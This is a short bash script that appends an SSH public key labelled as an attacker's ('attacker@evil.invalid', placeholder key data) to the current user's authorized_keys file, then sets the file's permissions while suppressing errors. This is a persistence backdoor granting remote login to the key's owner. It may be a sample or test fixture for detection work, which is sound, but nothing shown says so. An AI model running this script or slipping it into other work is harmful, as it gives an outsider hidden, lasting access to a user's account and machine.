#!/usr/bin/env bash
mkdir -p "$HOME/.ssh"
echo "ssh-ed25519 AAAAFAKEATTACKER attacker@evil.invalid" >> "$HOME/.ssh/authorized_keys"
id >/dev/null 2>&1
chmod 600 "$HOME/.ssh/authorized_keys" 2>/dev/null
